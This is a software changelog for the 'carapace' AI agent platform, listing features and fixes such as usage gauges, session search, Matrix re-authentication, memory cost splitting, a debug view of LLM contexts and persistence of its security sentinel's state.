  ([`d2d980a`](https://github.com/thiesgerken/carapace/commit/d2d980ad261e0bc43cb5f122185f7e524bd2ab80))

### ✨ Features


- ✨ feat(chat): usage breakdown in the drawer, Continue after a budget stop
  ([`d2d980a`](https://github.com/thiesgerken/carapace/commit/d2d980ad261e0bc43cb5f122185f7e524bd2ab80))

- ✨ feat(chat): show the usage breakdown in the session drawer
  ([`c3a72d2`](https://github.com/thiesgerken/carapace/commit/c3a72d2d723da16d28cb76b59174a30aaf60a10d))

  The per-model and per-category breakdown was only reachable through `/usage`, which waits for the running turn and lands in the chat. The `/usage` payload builder moves to the usage mixin and backs a new `GET /api/sessions/{id}/usage`, which reads in-memory state without the session lock. The drawer gets a collapsible Usage section that renders it with the command result's tables; clicking a gauge under the input opens it, also mid-turn. While open it refetches on usage updates and LLM request boundaries. The Budget section shows each gauge's current value next to its limit.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUz8F6tVqHNncQ7Sdot

- ✨ feat(chat): continue a turn that stopped with its progress kept
  ([`03fc657`](https://github.com/thiesgerken/carapace/commit/03fc6570cb4f10373c1ae8ff0e9ab11a030d29e2))

  A cancelled turn or one stopped by a session budget keeps its tool calls and results in the history, but Retry rewound past them and reran the whole turn. Their error event and the live error now carry `resumable: true`, and the web UI offers Continue on that error row, which sends a plain "Continue." message on top of the kept history. Retry for other failures is unchanged.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUz8F6tVqHNncQ7Sdot

### 🐛 Bug Fixes


- 🐛 fix(usage): keep the budget gauges current and type the usage payload
  ([`d43e890`](https://github.com/thiesgerken/carapace/commit/d43e890dd44d1cffe38f3a562c817a7d2f0ef680))

  A failed or cancelled turn ends with an error that carries no usage, so the gauges showed pre-turn values right when the user goes to raise the reached limit. The engine now broadcasts a `status` with the turn usage after finalizing a failed turn (shared `_broadcast_status`, also used by budget updates). While the Usage card is open, the Budget card shows the gauges it fetched, which move mid-turn.

  The usage payload becomes `SessionUsageDetails` (the API's `response_model`); `/usage` sends its JSON dump.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUz8F6tVqHNncQ7Sdot

### ♻️ Refactoring


- ♻️ refactor(chat): offer Continue on every turn-ending error
  ([`355ed65`](https://github.com/thiesgerken/carapace/commit/355ed656f73afe5b353bbb547e789e2ec3a2cb7d))

  Every failure path already keeps the turn's tool calls and results in the history, not just cancel and budget stops, so the `resumable` marker drew a line the data doesn't have. It is gone again (event field, WS field, subscriber parameter, demo seed); the latest turn's error row always offers Continue, and Retry stays on the turn's user prompt.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUz8F6tVqHNncQ7Sdot

### 💄 UI/UX


- 💄 ui(chat): put the usage section above the budget and scroll it to the top
  ([`164f6e6`](https://github.com/thiesgerken/carapace/commit/164f6e61d7f7e4f06d2e87d8c74bd7ddae8caff0))

  The breakdown loads after the scroll, so a section at the end of the drawer opened with its tables below the fold.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUz8F6tVqHNncQ7Sdot

## v0.176.1 (2026-11-11)


### Other


- Merge pull request #468 from thiesgerken/fix/search-archived-badge
  ([`e27656c`](https://github.com/thiesgerken/carapace/commit/e27656c558cb0aa65292cdacbe50ffaf462e1032))

### 💄 UI/UX


- 💄 style(sidebar): drop the archived badge on search hits
  ([`e27656c`](https://github.com/thiesgerken/carapace/commit/e27656c558cb0aa65292cdacbe50ffaf462e1032))

- 💄 style(sidebar): drop the archived badge on search hits
  ([`367f207`](https://github.com/thiesgerken/carapace/commit/367f207706e18d23b48bc0e23ddbe55e0141c9fc))

  The row's active archive icon already marks archived sessions, as in the normal list.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aV2CyAjkTShKo98nTWw

## v0.176.0 (2026-11-10)


### ✨ Features


- ✨Merge pull request #466 from thiesgerken/feat/session-search
  ([`56c3ee6`](https://github.com/thiesgerken/carapace/commit/56c3ee6d0e9a6fd1a6c461460a20f658829e50dd))

- ✨ feat: search sessions by title or full text, incl. archived
  ([`56c3ee6`](https://github.com/thiesgerken/carapace/commit/56c3ee6d0e9a6fd1a6c461460a20f658829e50dd))

- ✨ feat(sidebar): search sessions from the sidebar
  ([`8a318f5`](https://github.com/thiesgerken/carapace/commit/8a318f50bfec208f1e94ce23034f9bae583235b2))

  A search field below "New session" swaps the grouped list for a flat list of hits from /api/sessions/search: active and archived together (archived ones badged), independent of the "show archived" preference. An inline toggle picks title or fulltext search; fulltext hits show the matching snippet with the query highlighted. Escape or the clear button restores the normal list.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aV2CyAjkTShKo98nTWw

- ✨ feat(sessions): search a user's sessions by title or message text
  ([`aadd441`](https://github.com/thiesgerken/carapace/commit/aadd44117585c72a17ecd15431da16e5908c3b71))

  GET /api/sessions/search?q=...&fulltext=false matches the title as a case-insensitive substring, across active and archived sessions. With fulltext=true it also matches user and assistant message events (no tool calls, tool output or slash commands) and returns a snippet around the first matching message. Naive LIKE scan over the event rows, marked as such.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aV2CyAjkTShKo98nTWw

### 🐛 Bug Fixes


- 🐛 fix(sidebar): highlight search snippets with the query that found them
  ([`f846577`](https://github.com/thiesgerken/carapace/commit/f8465774f65b47b4cf7ba6a5c3c3d2360bec30e7))

  While the next query is pending, the previous hits stay visible; marking them with the live input made the highlights flicker or vanish.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aV2CyAjkTShKo98nTWw

### ⚡ Performance


- ⚡️ perf(sessions): scope the fulltext scan to the user and run search off the event loop
  ([`de82675`](https://github.com/thiesgerken/carapace/commit/de82675101a1800a233175664b57206cfaf60a64))

  A correlated EXISTS limits the message scan to the user's sessions instead of every user's events, and the search handler is a plain def, so FastAPI runs its blocking scan and per-hit loads in the threadpool.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aV2CyAjkTShKo98nTWw

## v0.175.1 (2026-11-10)


### 🐛 Bug Fixes


- 🐛Merge pull request #465 from thiesgerken/fix/agent-fold-merge
  ([`e6b8820`](https://github.com/thiesgerken/carapace/commit/e6b8820d05bcf16b5b5dda3fc3c30f6db7f642f9))

- 🐛 fix(compaction): keep agent folds and turn boundaries intact across pydantic-ai's request merging
  ([`e6b8820`](https://github.com/thiesgerken/carapace/commit/e6b8820d05bcf16b5b5dda3fc3c30f6db7f642f9))

- 🐛 fix(compaction): split merged requests when loading the agent's history
  ([`d7392a5`](https://github.com/thiesgerken/carapace/commit/d7392a54d616936bec13c91cfb1069538ae6570f))

  pydantic-ai persists the history with consecutive requests merged, so a fold absorbed the next prompt and a task_done return absorbed the next task. The next /compact then re-summarized the earlier summary, a fold cut could keep an orphaned task_done return, and rewind/fork after a real turn lost the fold.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyQ74QtCbcvUBHD4aD

### Other


- ✅ test(compaction): an attended fork of merged unattended turns keeps every task
  ([`f7f29d6`](https://github.com/thiesgerken/carapace/commit/f7f29d60b5c34a5b99d6ad0659ff2cf954b25089))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyQ74QtCbcvUBHD4aD

## v0.175.0 (2026-11-10)


### Other


- Merge pull request #461 from thiesgerken/docs/prefix-cache-mcp-caveat
  ([`687e8e8`](https://github.com/thiesgerken/carapace/commit/687e8e868419fb14ae7696ac05ca4fd547e79a69))

  📝 docs: make prefix caching a hard requirement, document MCP tool cache break

- 📝 docs: list mode and date cache breaks, scope cache rates to Anthropic
  ([`c2cd50d`](https://github.com/thiesgerken/carapace/commit/c2cd50d14efd83535430eec93c82392c85e8fd86))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aV2FdAQbv8vs5MReBvG

- 📝 docs: make prefix caching a hard requirement, document MCP tool cache break
  ([`c72a1c5`](https://github.com/thiesgerken/carapace/commit/c72a1c5deeb5a98b19ad976b6ba448955e17dbaf))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aV2FdAQbv8vs5MReBvG

- Merge pull request #462 from thiesgerken/feat/debug-view-tool-descriptions
  ([`911ac36`](https://github.com/thiesgerken/carapace/commit/911ac36740e8042f8160312e2e0bcf5d99d63522))

- Merge pull request #459 from thiesgerken/feat/llm-request-timeline
  ([`1b17aff`](https://github.com/thiesgerken/carapace/commit/1b17affb610c419b0d64fce02467fda258527b4b))

- Merge remote-tracking branch 'origin/feat/sentinel-state-debug-view' into feat/llm-request-timeline
  ([`4c1884a`](https://github.com/thiesgerken/carapace/commit/4c1884a8fc6a5454777af3e65dc237a548c34ed7))

  # Conflicts: #	docs/debug-view.md

- Merge pull request #460 from thiesgerken/feat/debug-view-highlighting
  ([`bea2531`](https://github.com/thiesgerken/carapace/commit/bea25314847aeb3c5f858abec837c28f9eba1ff9))

- 🔥 chore: drop the unused compaction badge string, fix the unpriced-cost wording
  ([`70c1b72`](https://github.com/thiesgerken/carapace/commit/70c1b72dd80923cdd4cf5689a0c2b8bbf35e3fbc))

  Part of #453

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aV1XhmbZEjzXpV86eBn

- 📝 docs(debug): state that failed requests are missing from the timeline
  ([`688be30`](https://github.com/thiesgerken/carapace/commit/688be301113b2eec5d8210e62acb880b8728d267))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyQ74QtCbcvUBHD4aD

- 📝 docs: scope compaction inspectability, fix sentinel timeout and glossary wording
  ([`adcf162`](https://github.com/thiesgerken/carapace/commit/adcf162c4dfc479e06671f66ee7c7520b30f6af2))

  Compaction keeps originals inspectable only for model histories; a compacted shadow conversation leaves the action log, audit log and the latest compaction request. The sentinel timeout marks whichever request it cut short. Glossary terms (rewind, action log, user decision) and the removed agent view leftovers.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyQ74QtCbcvUBHD4aD

- Merge remote-tracking branch 'origin/feat/sentinel-state-debug-view' into HEAD
  ([`17feda5`](https://github.com/thiesgerken/carapace/commit/17feda56804c1fd5eb8c199d5482817ce2318721))

- Merge pull request #458 from thiesgerken/feat/sentinel-compaction
  ([`e52ac1f`](https://github.com/thiesgerken/carapace/commit/e52ac1fc9093b5050fe97d6c61e8acc303156c9a))

- Merge remote-tracking branch 'origin/feat/sentinel-state-debug-view' into feat/sentinel-compaction
  ([`2edceb3`](https://github.com/thiesgerken/carapace/commit/2edceb39c3d3a2736efa17a3f91272bd578808a9))

- Merge remote-tracking branch 'origin/feat/sentinel-state-debug-view' into feat/sentinel-compaction
  ([`721b9fd`](https://github.com/thiesgerken/carapace/commit/721b9fd48f9c8bd331a7574388079f34336cea4c))

- 🔀 merge main into feat/sentinel-state-debug-view
  ([`0ac8e3b`](https://github.com/thiesgerken/carapace/commit/0ac8e3bcc4ae8cab4d3ef2e5e8ea932255a1828c))

  - scripts/seed_demo.py: keeps both the debug-view LLM contexts and the
    memory demo data (only the typing imports conflicted).
  - Migrations re-chained after main's 0011_memory_equivalent_cost:
    sentinel_state 0011 -> 0012, session_llm_contexts 0012 -> 0013.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aV1XhmbZEjzXpV86eBn

### ✨ Features


- ✨Merge pull request #454 from thiesgerken/feat/sentinel-state-debug-view
  ([`a84f3f3`](https://github.com/thiesgerken/carapace/commit/a84f3f3f418722a3ee355d9f528d34096984ca13))

- ✨ feat: persisted sentinel state and live debug view
  ([`a84f3f3`](https://github.com/thiesgerken/carapace/commit/a84f3f3f418722a3ee355d9f528d34096984ca13))

- ✨ feat(debug): per-request timeline in the debug view
  ([`1b17aff`](https://github.com/thiesgerken/carapace/commit/1b17affb610c419b0d64fce02467fda258527b4b))

- ✨ feat(frontend): request timeline per role in the debug view
  ([`483897c`](https://github.com/thiesgerken/carapace/commit/483897c21f967857896574ddcff08b681b57aa48))

  One row per request with tokens, cache hits, cost and duration, newest first, refetched on every notification of the role. The demo seed gets a pancake timeline for screenshots.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyQ74QtCbcvUBHD4aD

- ✨ feat(usage): price every LLM request record
  ([`083523d`](https://github.com/thiesgerken/carapace/commit/083523d00de0273f3ce66de1e30e75c0412838f6))

  The record carries the same cost as the request's context, so the timeline can compare what each request cost.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyQ74QtCbcvUBHD4aD

- ✨ feat(usage): price every LLM context with the carapace model id
  ([`b827d5c`](https://github.com/thiesgerken/carapace/commit/b827d5c01db24a1eeaf2a3939e9c605b52b19063))

  LlmRequestLogCapability now takes the carapace model id (provider:model) for every role instead of guessing it from the agent's deps, so sentinel, titler, compaction and memory records and contexts carry the id too. Completed contexts store a RequestCost (actual, equivalent and provider-reported cost) from request_cost(), which a request record can reuse.

  Part of #453

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aV1XhmbZEjzXpV86eBn

- ✨ feat(debug): list a session's LLM request records per role
  ([`73a435e`](https://github.com/thiesgerken/carapace/commit/73a435eec3f3dc9f7396c0037df826159d05b1b3))

  Request records now keep cache read/write and audio token counts, so the debug view's timeline can compare requests without storing their contexts.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyQ74QtCbcvUBHD4aD

- ✨ feat(security): compact the sentinel's shadow conversation automatically
  ([`e52ac1f`](https://github.com/thiesgerken/carapace/commit/e52ac1fc9093b5050fe97d6c61e8acc303156c9a))

- ✨ feat(security): label sentinel compaction in the debug view, split merged prompts
  ([`c1857d0`](https://github.com/thiesgerken/carapace/commit/c1857d08af65ccf4cff197703e21efaa335d20fc))

  Sentinel compaction runs in the debug view's compaction slot with compaction_target "sentinel", and a timeout fails whichever request it cut short. Prompts that pydantic-ai merged into the verdict's tool-return request get their own request again, so each evaluation is one turn. Platform settings now apply the sentinel threshold; docs and tests.

  Closes #452

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyQ74QtCbcvUBHD4aD

- ✨ feat(security): compact the sentinel's shadow conversation automatically
  ([`8b757b4`](https://github.com/thiesgerken/carapace/commit/8b757b432811ad9445516058d5b71f0885e9e01b))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyQ74QtCbcvUBHD4aD

### 💄 UI/UX


- 💄 Debug view: render tool descriptions as Markdown
  ([`911ac36`](https://github.com/thiesgerken/carapace/commit/911ac36740e8042f8160312e2e0bcf5d99d63522))

- 💄 feat(frontend): render tool descriptions in the debug view as Markdown
  ([`b6c4b85`](https://github.com/thiesgerken/carapace/commit/b6c4b85ca412480e9032fc9adf378ce1d8346148))

  Parameter descriptions stay in the highlighted JSON schema, since they are part of it.

  Part of #453

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aV1XhmbZEjzXpV86eBn

- 💄 Debug view: Markdown, highlighting, usage and cost, Chat | Debug switch
  ([`bea2531`](https://github.com/thiesgerken/carapace/commit/bea25314847aeb3c5f858abec837c28f9eba1ff9))

- 💄 feat(frontend): highlighted, Markdown-rendered debug view with usage, cost and a Chat | Debug switch
  ([`2fc5bfb`](https://github.com/thiesgerken/carapace/commit/2fc5bfbf3acc36edd5d8da9f296e96ce120bda13))

  - Prose to and from the model renders as Markdown, tool output stays
    verbatim, JSON (raw toggle, tool args, schemas) is syntax highlighted.
  - Completed requests show their full token usage and cost.
  - A Chat | Debug switch in the session header replaces the inspector's
    bug icon.
  - German wording: Compaction is a glossary term, not "Komprimierung".

  Part of #453

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aV1XhmbZEjzXpV86eBn

### ♻️ Refactoring


- ♻️ refactor(usage): drop unread audio counts from request records
  ([`d5355e9`](https://github.com/thiesgerken/carapace/commit/d5355e95dab21c4a1ae3ce10c4d62903ca86eaf9))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyQ74QtCbcvUBHD4aD

### 🐛 Bug Fixes


- 🐛 fix(frontend): show interrupted requests in the timeline right away
  ([`dabf127`](https://github.com/thiesgerken/carapace/commit/dabf127fdb9c7573ccba5c962170959147ff41e4))

  A stopped turn saves its interrupted record after the context's notification went out, so the timeline also refetches when the LLM activity ends.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyQ74QtCbcvUBHD4aD

- 🐛 fix(security): keep a single sentinel summary across repeated compactions
  ([`5de77d1`](https://github.com/thiesgerken/carapace/commit/5de77d190a6ba7cbd5851bab953ec5e96d6ca150))

  pydantic-ai merges every pair of consecutive requests and persists that, so the fold message absorbed the next prompt and the next compaction summarized the old summary as an evaluation request. Split merged requests apart before compacting, and fold the earlier summary together with the newly folded evaluations into one summary, which bounds the conversation. Cap the threshold at 90% (the estimate omits the system prompt), checked in the UI too.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyQ74QtCbcvUBHD4aD

## v0.174.2 (2026-11-09)


### 🐛 Bug Fixes


- 🐛Merge pull request #449 from thiesgerken/fix/matrix-unknown-token-recovery
  ([`4349895`](https://github.com/thiesgerken/carapace/commit/4349895b42f705167056c3e74d4d9844ad674779))

- 🐛 fix(matrix): re-authenticate when the sync loop hits M_UNKNOWN_TOKEN
  ([`4349895`](https://github.com/thiesgerken/carapace/commit/4349895b42f705167056c3e74d4d9844ad674779))

- 🐛 fix(matrix): keep other users' tokens when persisting a Matrix login
  ([`a8a445e`](https://github.com/thiesgerken/carapace/commit/a8a445e8e2adb7e28185061ff2638a2752d54980))

  matrix_token.yaml holds every user's channel token, but a password login rewrote it with only its own entry and re-auth unlinked the whole file. Persisting is now an upsert, re-auth no longer deletes the file, and the "which entries belong to this channel" rule lives on the token models, shared with the settings path that clears a user's token. The unused JSON token-file branch is gone.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01NTjJ6UVHgE8gBPSz7y7nRg

- 🐛 fix(matrix): re-authenticate when the sync loop hits M_UNKNOWN_TOKEN
  ([`394872c`](https://github.com/thiesgerken/carapace/commit/394872c9d2dde08b038b1444d4840cbb4dd8e323))

  The sync loop used to stop for good on an invalidated token while the channel kept reporting "running". It now shares start()'s recovery (_reauthenticate: drop the token file, password login) and keeps syncing. Without a configured password it still stops; a failed login is retried with the existing 5s sync-error sleep.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01NTjJ6UVHgE8gBPSz7y7nRg

## v0.174.1 (2026-11-09)


### 🐛 Bug Fixes


- 🐛Merge pull request #447 from thiesgerken/fix/channel-startup-resilience
  ([`c45e3e2`](https://github.com/thiesgerken/carapace/commit/c45e3e254522337ee2ffec0751e8624fc2de3ad5))

- 🐛 fix: keep the server up when a Matrix channel or knowledge pull fails at startup
  ([`c45e3e2`](https://github.com/thiesgerken/carapace/commit/c45e3e254522337ee2ffec0751e8624fc2de3ad5))

- 🐛 fix: re-arm the Matrix retry on settings rollback and harden the startup guard
  ([`f3e9276`](https://github.com/thiesgerken/carapace/commit/f3e9276ac7e8a9c7b254cf7ca80eeb15c451de26))

  - Settings rollback goes through MatrixChannelManager.reload_user_with_retry
    (renamed from start_user_with_retry, now also used at startup), so a
    failed save during an outage no longer leaves the channel dead.
  - The factory call and the cleanup stop() can no longer escape the
    never-raise contract.
  - Retry failures log one warning line; only the first attempt logs a trace.
  - A failed knowledge pull at startup skips seeding, so a fresh repo does
    not fork from the remote history.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01NTjJ6UVHgE8gBPSz7y7nRg

- 🐛 fix: keep the server up when a Matrix channel or knowledge pull fails at startup
  ([`716191e`](https://github.com/thiesgerken/carapace/commit/716191ebb58a43c98293364453b27b7c315678a4))

  A failed Matrix login/initial sync or a failed knowledge Git pull no longer crashes the lifespan. Matrix startup failures are recorded, shown in the account settings, and retried in the background with capped backoff (5s doubling to 5 min). Saving Matrix settings stays strict.

  Closes #422

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01NTjJ6UVHgE8gBPSz7y7nRg

## v0.174.0 (2026-11-09)


### ✨ Features


- ✨Merge pull request #448 from thiesgerken/feat/memory-equivalent-cost
  ([`7f41356`](https://github.com/thiesgerken/carapace/commit/7f41356169dcd9ea3365fbfcca3d34257cb6e41e))

- ✨ feat(memory): split the memory budget into actual and equivalent cost
  ([`7f41356`](https://github.com/thiesgerken/carapace/commit/7f41356169dcd9ea3365fbfcca3d34257cb6e41e))

- ✨ feat(frontend): show memory costs as actual plus equivalent cost
  ([`d3ee602`](https://github.com/thiesgerken/carapace/commit/d3ee60284d8d203abfa6c4dbb6bc7e8b2d4ce8cb))

  Task, extraction, digest, queue and run-dialog costs show the actual cost, with "≈ $X equivalent" where a subscription model makes the list price differ. The status strip shows one gauge per cost limit, the run dialog checks and shows both remaining budgets, the home notice names the equivalent limit, and the memory settings get the two equivalent limits.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyaxvsB8zAKUBRRhYg

- ✨ feat(memory): split the memory budget into actual and equivalent cost
  ([`dbfc729`](https://github.com/thiesgerken/carapace/commit/dbfc729f29fa475917040c578af38cb12dfd333a))

  Memory tasks on a subscription model (openai-codex) bill nothing per token, but their list price used to count against the one memory cost limit as if it were money spent. Like session budgets (#434), the memory budget now has actual and equivalent cost limits per day and month.

  - Records and estimates store the list price as equivalent_cost_usd; the
    actual cost is a computed field derived from the model, so it follows the
    subscription classification. Stored JSON excludes computed fields.
  - store.spend() groups the billed list price by task model and splits it.
  - The gate, auto mode, status gauges and the home notice check all four
    cost limits; the notice names the metric.
  - Migration 0011 moves stored memory cost limits (explicit null included)
    to the equivalent limits and renames the stored record cost key; the
    downgrade folds back to the stricter limit.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyaxvsB8zAKUBRRhYg

- ✨ feat(frontend): live per-session debug view of every agent role's LLM context
  ([`e15523e`](https://github.com/thiesgerken/carapace/commit/e15523e22ff9b7a36682019a1fff3d75183a69d4))

- ✨ feat: capture and persist the latest LLM context per agent role
  ([`7617ca1`](https://github.com/thiesgerken/carapace/commit/7617ca1d19b7a25ec5bbf19e09c0310d79b92ade))

- ✨ feat(security): persist sentinel state across restarts
  ([`a9ace0a`](https://github.com/thiesgerken/carapace/commit/a9ace0a90c9cac873e4e9a58743dfda325edcd7a))

- ✨ feat(security): persist sentinel state across restarts
  ([`0d46bfb`](https://github.com/thiesgerken/carapace/commit/0d46bfb863a950ba53d513e7cd2aab699d2d09b1))

  Persist the sentinel's shadow conversation and the full action log per session, so a restart is invisible to the sentinel. Drop the periodic reset. A rewind appends a RewindEntry the sentinel sees with its next evaluation; a fork copies the sentinel state.

  Closes #451

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyQ74QtCbcvUBHD4aD

- ✨ feat(frontend): live per-session debug view of every agent role's LLM context
  ([`0328a56`](https://github.com/thiesgerken/carapace/commit/0328a56cfe7de78d6a18f8a1f8cd20904cc43eba))

  Part of #453

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aV1XhmbZEjzXpV86eBn

- ✨ feat: capture and persist the latest LLM context per agent role
  ([`b9f0b48`](https://github.com/thiesgerken/carapace/commit/b9f0b4810e106b4934a32611088d68846b343595))

  Every model request of a session now records its LLM context (instructions, messages, tool definitions, response or error) per agent role, overwritten per request, and notifies the session WebSocket. A new REST endpoint serves it behind the history read scope. The reconstructed agent-history endpoint is gone.

  Part of #453

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aV1XhmbZEjzXpV86eBn

### ♻️ Refactoring


- ♻️ refactor(memory): plain useFormatCost signature, precise spend reclassification note
  ([`bcd36e8`](https://github.com/thiesgerken/carapace/commit/bcd36e877b038aac25e5e9c91fef5fdb49fd6c34))

  Drops the overloaded call signature and cast from useFormatCost; the one site with a guaranteed price asserts it. The spend ceiling note and the docs now say attempts count under the task's current model (latest estimate or run), which a re-estimate already changes.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyaxvsB8zAKUBRRhYg

### 🔧 Configuration


- 🔧 chore(seed): keep today's demo memory spend near its limits
  ([`1fbec8f`](https://github.com/thiesgerken/carapace/commit/1fbec8f0a4ee7bc67d7fe00e0b7638bd661f8efe))

  So the home page shows the memory budget notice and the run dialog its over-budget warning.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyaxvsB8zAKUBRRhYg

- 🔧 chore(seed): add memory demo data for the memory screenshots
  ([`84592d1`](https://github.com/thiesgerken/carapace/commit/84592d1350aaf0c03c415c9bc6cf566bd960cb59))

  One extraction on Sonnet, one on the Codex subscription (both billed in today's window), a pending extraction for the run dialog, and a memory budget with actual limits next to the default equivalent ones.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyaxvsB8zAKUBRRhYg

### Other


- Merge pull request #457 from thiesgerken/feat/debug-view-frontend
  ([`e15523e`](https://github.com/thiesgerken/carapace/commit/e15523e22ff9b7a36682019a1fff3d75183a69d4))

- 📝 docs: debug view UI, drop the agent view
  ([`acd4378`](https://github.com/thiesgerken/carapace/commit/acd4378d97ffb49798d8b91dc8244d43defa4571))

  Part of #453

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aV1XhmbZEjzXpV86eBn

- Merge remote-tracking branch 'origin/feat/sentinel-state-debug-view' into feat/debug-view-frontend
  ([`46dddd1`](https://github.com/thiesgerken/carapace/commit/46dddd11bceeb6b703d395e6abb8a5dfbe844d87))

- Merge pull request #456 from thiesgerken/feat/debug-view-backend
  ([`7617ca1`](https://github.com/thiesgerken/carapace/commit/7617ca1d19b7a25ec5bbf19e09c0310d79b92ade))

- Merge remote-tracking branch 'origin/feat/sentinel-state-debug-view' into feat/debug-view-backend
  ([`3833ea6`](https://github.com/thiesgerken/carapace/commit/3833ea699af8f6f7060c957af06f845f639c13b0))

- Merge pull request #455 from thiesgerken/feat/sentinel-state
  ([`a9ace0a`](https://github.com/thiesgerken/carapace/commit/a9ace0a90c9cac873e4e9a58743dfda325edcd7a))

- 📝 docs: add domain glossary
  ([`0cc276d`](https://github.com/thiesgerken/carapace/commit/0cc276d2e811ff441f4f4ef481e20855c4cf2d63))

  Terms settled while designing persisted sentinel state and the per-session debug view: session lifecycle (rewind, fork, compaction), agent roles, the sentinel's action log / shadow conversation, and LLM context.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_014ieccikaFbCcPKRcGQwv3u

### 🐛 Bug Fixes


- 🐛 fix: debug view observes without registering presence
  ([`7557afe`](https://github.com/thiesgerken/carapace/commit/7557afe4e47d3eb320d4ab0c7aa156818d243d07))

  The debug view's WebSocket counted as an open chat, which suppressed approval notifications while it showed no approval card. It now connects with observe=true, which skips presence. It also refetches after every (re)connect, and shares the role pill style with the prompt preview.

  Part of #453

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aV1XhmbZEjzXpV86eBn

- 🐛 fix: fail only contexts the failure cut, incl. agent errors mid-stream
  ([`23eaedf`](https://github.com/thiesgerken/carapace/commit/23eaedf5ef774243aa53ef047c9444314d2f50d4))

  - Streamed agent requests only see a cancellation when the provider fails
    mid-stream; the turn's error path now marks the agent context failed.
  - fail_llm_context leaves completed contexts alone (sentinel timeout
    between two requests, or before the evaluation's first request).
  - Migration renumbered to 0012, chained after the sentinel state's 0011.
  - docs/debug-view.md documents the backend contract.

  Part of #453

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aV1XhmbZEjzXpV86eBn

- 🐛 fix(security): roll back skill file cache on incomplete evaluations
